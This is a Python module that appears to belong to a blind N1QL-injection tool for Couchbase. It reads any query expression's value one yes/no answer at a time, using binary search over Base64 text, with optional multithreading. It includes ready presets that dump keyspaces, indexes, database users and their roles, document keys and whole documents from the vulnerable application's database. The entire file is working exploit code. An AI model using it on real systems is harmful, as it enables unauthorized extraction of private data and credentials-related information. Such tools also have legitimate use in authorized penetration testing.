"""Read the value of any N1QL expression one yes/no question at a time."""

import base64
import json
from concurrent.futures import ThreadPoolExecutor

# The Base64 alphabet in byte order, so that string comparison in N1QL (raw UTF-8 bytes) allows a binary search.
ALPHABET = sorted("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/=")


class ExtractError(Exception):
    pass


def wrap(expression):
    """Couchbase BASE64() encodes the JSON form of any value: plain ASCII whatever the data, no quotes to escape."""
    return f"BASE64({expression})"


def read_length(oracle, encoded, ceiling=262144):
    if not oracle.ask(f"LENGTH({encoded}) > 0"):
        raise ExtractError("the expression returned nothing (MISSING), or it is not allowed")
    high = 16
    while oracle.ask(f"LENGTH({encoded}) > {high}"):
        high *= 2
        if high > ceiling:
            raise ExtractError(f"the value is longer than {ceiling} characters: narrow the expression")
    low = high // 2 if high > 16 else 0
    while low + 1 < high:  # invariant: low < length <= high
        mid = (low + high) // 2
        if oracle.ask(f"LENGTH({encoded}) > {mid}"):
            low = mid
        else:
            high = mid
    return high


def read_char(oracle, encoded, position):
    q = oracle.quote
    low, high = 0, len(ALPHABET) - 1
    while low < high:
        mid = (low + high) // 2
        if oracle.ask(f"SUBSTR({encoded},{position},1) > {q}{ALPHABET[mid]}{q}"):
            low = mid + 1
        else:
            high = mid
    return ALPHABET[low]


def read_value(oracle, expression, threads=1, progress=None, on_length=None):
    """Return the Python value of the N1QL expression."""
    encoded = wrap(expression)
    length = read_length(oracle, encoded)
    if on_length:
        on_length(length)
    chars = [None] * length

    def one(position):
        chars[position] = read_char(oracle, encoded, position)
        if progress:
            progress(sum(c is not None for c in chars), length)

    if threads > 1:
        with ThreadPoolExecutor(max_workers=threads) as pool:
            list(pool.map(one, range(length)))
    else:
        for position in range(length):
            one(position)
    text = "".join(chars)
    try:
        return json.loads(base64.b64decode(text).decode("utf-8"))
    except Exception:
        raise ExtractError(f"could not decode what was read ({text[:60]}...): the answers were not stable. "
                           "Give lists a fixed order (ORDER BY), or try a lower rate and --threads 1")


def ident(name):
    """Quote a keyspace path: shop.inventory.products -> `shop`.`inventory`.`products`."""
    return ".".join("`" + part.strip("`").replace("`", "") + "`" for part in name.split("."))


def presets(quote):
    q = quote
    return {
        "version": ("Query engine and server version", lambda a: "{'n1ql': VERSION(), 'server': DS_VERSION()}".replace("'", q)),
        "keyspaces": ("Buckets and collections visible to the database user",
                      lambda a: f"(SELECT RAW k.`path` FROM system:all_keyspaces k WHERE k.`path` NOT LIKE {q}system:%{q} "
                                "ORDER BY k.`path`)"),
        "buckets": ("Bucket names (works on servers older than 7.0)", lambda a: "(SELECT RAW k.name FROM system:keyspaces k ORDER BY k.name)"),
        "indexes": ("Index names and the keyspace of each",
                    lambda a: "(SELECT i.name, i.keyspace_id FROM system:indexes i ORDER BY i.keyspace_id, i.name)"),
        "whoami": ("Database user of the application", lambda a: "CURRENT_USERS()"),
        "users": ("Database users and their roles (only works when the application is a database administrator)",
                  lambda a: "(SELECT u.id, u.domain, u.roles FROM system:user_info u ORDER BY u.id)"),
        "count": ("Number of documents in --keyspace", lambda a: f"(SELECT RAW COUNT(*) FROM {ident(a.keyspace)} d)[0]"),
        "keys": ("Document keys in --keyspace (--limit, --offset)",
                 lambda a: f"(SELECT RAW META(d).id FROM {ident(a.keyspace)} d ORDER BY META(d).id LIMIT {int(a.limit)} OFFSET {int(a.offset)})"),
        "docs": ("Documents in --keyspace (--limit, --offset, optional --where)",
                 lambda a: f"(SELECT RAW d FROM {ident(a.keyspace)} d {('WHERE ' + a.where) if a.where else ''} "
                           f"ORDER BY META(d).id LIMIT {int(a.limit)} OFFSET {int(a.offset)})"),
        "doc": ("One document from --keyspace by --key",
                lambda a: f"(SELECT RAW d FROM {ident(a.keyspace)} d USE KEYS {q}{a.key}{q})[0]"),
    }
